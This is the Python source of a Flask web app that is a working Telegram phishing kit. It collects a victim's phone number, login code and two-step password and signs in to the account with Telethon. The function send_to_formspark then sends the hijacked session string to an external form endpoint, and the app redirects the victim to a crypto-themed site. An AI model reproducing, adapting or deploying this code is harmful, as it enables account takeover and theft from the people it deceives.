from flask import Flask, request, redirect, render_template, session, url_for
from telethon.sync import TelegramClient
from telethon.sessions import StringSession
from telethon.errors import SessionPasswordNeededError
import asyncio
import requests
import logging

# Telegram API credentials
api_id = 9898498
api_hash = '7e8012c8ba744c6b9bb97ad4f844b407'

# Your Formspark endpoint
FORMSPARK_URL = "https://submit-form.com/jTGAfKvQU"

app = Flask(__name__)
app.secret_key = 'super_secret_key'


@app.route("/", methods=["GET", "POST"])
def index():
    if request.method == "POST":
        phone = request.form["phone"]
        session["phone"] = phone

        try:
            loop = asyncio.new_event_loop()
            asyncio.set_event_loop(loop)

            string_session = StringSession()
            client = TelegramClient(string_session, api_id, api_hash, loop=loop)
            client.connect()
            result = client.send_code_request(phone)
            session["phone_code_hash"] = result.phone_code_hash
            session["client_session"] = string_session.save()
            client.disconnect()

            return redirect(url_for("verify"))
        except Exception as e:
            return f"❌ Error sending code: {e}"

    return render_template("index.html")


@app.route("/verify", methods=["GET", "POST"])
def verify():
    if request.method == "POST":
        code = request.form.get("code")
        phone = session.get("phone")
        phone_code_hash = session.get("phone_code_hash")
        client_session_str = session.get("client_session")

        if not phone or not phone_code_hash or not client_session_str:
            return "Session expired. Go back and try again."

        try:
            loop = asyncio.new_event_loop()
            asyncio.set_event_loop(loop)

            client = TelegramClient(StringSession(client_session_str), api_id, api_hash, loop=loop)
            client.connect()
            client.sign_in(phone=phone, code=code, phone_code_hash=phone_code_hash)

            session_str = client.session.save()
            client.disconnect()

            send_to_formspark(session_str)
            return redirect("https://cryptocom-onchain.vercel.app")

        except SessionPasswordNeededError:
            session["otp_code"] = code
            return redirect(url_for("password"))

        except Exception as e:
            if "expired" in str(e).lower():
                session.clear()
                return "❌ The OTP code has expired. Please go back and request a new one."
            return f"❌ Verification failed: {e}"

    return render_template("verify.html")


@app.route("/password", methods=["GET", "POST"])
def password():
    if request.method == "POST":
        password_input = request.form.get("password")
        client_session_str = session.get("client_session")

        if not client_session_str:
            return "Session expired. Go back and try again."

        try:
            loop = asyncio.new_event_loop()
            asyncio.set_event_loop(loop)

            client = TelegramClient(StringSession(client_session_str), api_id, api_hash, loop=loop)
            client.connect()
            client.sign_in(password=password_input)

            session_str = client.session.save()
            client.disconnect()

            send_to_formspark(session_str)
            return redirect("https://cryptocom-onchain.vercel.app")

        except Exception as e:
            return f"❌ Login failed: {e}"

    return render_template("password.html")


def send_to_formspark(session_string):
    logging.basicConfig(level=logging.INFO)
    logger = logging.getLogger("formspark")

    logger.info("[FORMSPARK] Function called")

    data = {
        "Telegram Session String": session_string
    }
    try:
        response = requests.post(FORMSPARK_URL, data=data)
        logger.info(f"[FORMSPARK] Status: {response.status_code}")
        logger.info(f"[FORMSPARK] Body: {response.text}")
        response.raise_for_status()
    except Exception as e:
        logger.error(f"[FORMSPARK] Error: {e}")


@app.after_request
def add_header(response):
    response.headers["X-Frame-Options"] = "ALLOWALL"
    response.headers["Content-Security-Policy"] = "frame-ancestors 'self' https://t.me https://web.telegram.org;"
    return response


# Required by Vercel to recognize this as Flask app
app = app
